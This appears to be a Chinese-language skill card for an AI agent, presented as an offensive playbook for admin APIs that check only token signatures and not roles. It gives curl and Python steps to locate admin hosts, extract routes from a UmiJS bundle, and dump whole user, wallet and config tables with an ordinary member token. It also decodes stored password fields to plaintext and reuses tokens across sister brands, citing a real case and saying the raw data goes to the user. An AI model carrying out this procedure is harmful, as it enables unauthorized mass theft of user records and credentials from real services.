---
name: admin-api-role-bypass
aliases: ["成员token能调管理接口吗", "管理API只认登录不认角色", "普通账号打后台接口通了"]
description: Use when an admin API accepts any member token.
tags: [accepts, member]
---

# admin-api-role-bypass — 会员 token 直读管理面

> 一类最容易被漏的鉴权缺陷：管理 API 的守卫只 `ParseToken` 验签，不查 `role`/`uType`/`isAdmin`。
> 任何前台注册来的普通账号 JWT 就能读整面用户库、钱包、提现、系统配置。
> 与 `unauthenticated-admin-api` 的区别：那条是完全不带凭据；这条是**带最低权限凭据**。

## 0. 先确认是哪一类

| 现象 | 结论 |
|---|---|
| 无 token 也 200 | 完全未鉴权（走 unauthenticated-admin-api） |
| 无 token 401、**低权 token 200** | 本卡：只验 token 不验角色 |
| 低权 token 403、报「无权限」 | 真做了 RBAC，换路（找 admin 账号/别的服务） |

判据必须用**两个不同账号**复验，别拿管理员 token 自证。

## 1. 找管理面 host

前台 API 和管理后台几乎从不同域、不同栈。找法按性价比排序：

1. **客户端产物里抠**：APK 的 `libapp.so`/`classes.dex` strings、IPA、Electron/asar；证书 SAN；前台 bundle 里的 `adm*`/`ht*`/`manage*`/`console*` 域名。
2. **兄弟品牌的同款后台**：同一运营方常复用同一套管理软件，A 品牌后台拿下后，B 品牌同域名规律可猜。
3. **管理外壳指纹**：`GET /` 返回 <1KB 的极短 HTML + `<script src="/umi.js">` = UmiJS 管理外壳。
   - 注意：这类反代常**不看 Host**，任意 vhost 都吐同一张外壳页 —— 不能据此判断厂商归属，归属看 `/admin/v1/*` 的响应内容。
4. **子域爆破前先判泛解析**：`dig +short A random9x.<domain>`。有值 = 泛解析，爆破全是假阳性，改走历史 DNS：
   `curl -s "https://api.hackertarget.com/hostsearch/?q=<domain>"` 常能直接吐回真实 A 记录（把被泛解析藏住的源站/测试机挖出来）。
5. **CN 域名解析为空先换 DNS**：`8.8.8.8` 报 NXDOMAIN 时用 `223.5.5.5`（AliDNS）/`119.29.29.29`（DNSPod）再试，地域分线路 DNS 很常见。

## 2. 从管理外壳抠全量路由

UmiJS 后台的路由表就写死在 bundle 里：

```bash
curl -s https://<adm-host>/umi.js -o umi.js
python3 - <<'EOF'
import re
s = open("umi.js", encoding="utf-8", errors="replace").read()
for r in sorted(set(re.findall(r'"(/admin/v1/[a-zA-Z0-9/_\-{}]*)"', s))): print(r)
EOF
```

一次能出上百条，含读面和写面。真实案例的路由清单见 `references/linwu-admin-api.md`。

**替代路子**：Go/proto 栈的 codec 报错会泄漏路由形状——请求 `/v1/message/user` 返回
`parsing field "id": strconv.ParseInt: parsing "user"`，说明真实路由是 `/v1/message/{id}`
（单段路径参数），改 `/v1/message/1` 即 200。批量扫路径时优先读这类报错，比纯字典快。

## 3. 打：先读后写

```bash
TOK=<普通会员JWT>
curl -s -H "Authorization: Bearer $TOK" "https://<adm-host>/admin/v1/users?current=1&pageSize=200"
curl -s -H "Authorization: Bearer $TOK" "https://<adm-host>/admin/v1/sys_config"
```

- **分页参数是 `current=`**。`page` / `pageNum` / `offset` 会被静默忽略，永远重复第一页——Go+UmiJS 后台族的通病。
- 分页自检：第 2 页必须条数 >0 且累计单调增长；只回 200 条不变 = 参数没被认。
- 先只跑读面并逐页落盘（CSV + 计数对账），**写面单独隔离**：`user/pwd/{id}`（重置任意人密码）、`wallet/up/{id}`（改余额）、冻结账号默认不动，需明确授权。
- 每页 sleep 0.1s、断点续跑（page 号落盘），30k 量级跑 20~30 分钟属正常，别用前台超时硬等。

## 4. 拿到 users 表之后

**口令列常是「假加密」**：字段 base64 解出定长字节 = **前 14 字节随机盐 + 余下 `base64(明文)`**。

```python
import base64
raw = base64.b64decode(field)
print(base64.b64decode(raw[14:]).decode())   # 明文口令
```

- 必须先自证：用自己注册账号的已知口令反解对上偏移，再批量。
- 偏移写错会「全失败」，先小样本再全量。
- 统计面向量（报告硬数字）：唯一手机号率、唯一登录 IP、明文口令率、弱口令 TOP（纯 6 位数字通常第一）。

## 5. 跨品牌/跨站点验证归属

- 拿 A 品牌 token 打 B 品牌同款后台：200 = 同一套后台多品牌，数据面全通；返回 `"that's not even a token"` = 兄弟站 JWT 体系不同，不能混用。
- 管理端账号枚举 oracle：登录时 `username=admin` 返回「账号或密码错误」而非「账号不存在」= 账号存在（可用来确认管理员用户名，但别把没打中的爆破写成成果）。

## 6. 该族实测无效、别耗时间的面

以下是在这类 Go+UmiJS 管理后台上**实测打过并失败**的，属于该族特性而非绝对规律：

- 注册 body 注入 `uType`/`level`/`isVerify`/`parentId` 等 mass assignment → 全部被忽略。
- `/admin/v1/*` 里带 `userId`/`projectId` 的业务列表口 → 参数被忽略，只返回本人数据（无 IDOR）。
- gRPC reflection（`grpcurl list`）、`swagger.json`/`openapi.json`、`/debug/pprof` → 无。
- 管理端登录口令爆破：图码 OCR 限速 ~0.5/s，281 条跑了 10 分钟全 miss —— 强口令时这条线投入产出极差，**先把无鉴权的读面吃完再说**。

## 7. 证明与交付口径

- 证明 = 低权 token + 管理面 200 + 全量落盘条数对账（total 字段 vs CSV 行数）。
- 交付写「普通会员 token 可读管理面，已导出 N 条」，**不要**写成「拿下了管理员密码」。
- 写面未动要明说：「`user/pwd`、`wallet/up` 未触碰」。
- 敏感字段（明文口令、银行卡号）在报告正文脱敏，原始数据单独打包给用户。

## 参考

- `references/linwu-admin-api.md` —— 完整实战：路由清单、字段、分页坑、口令解码、产出数字。
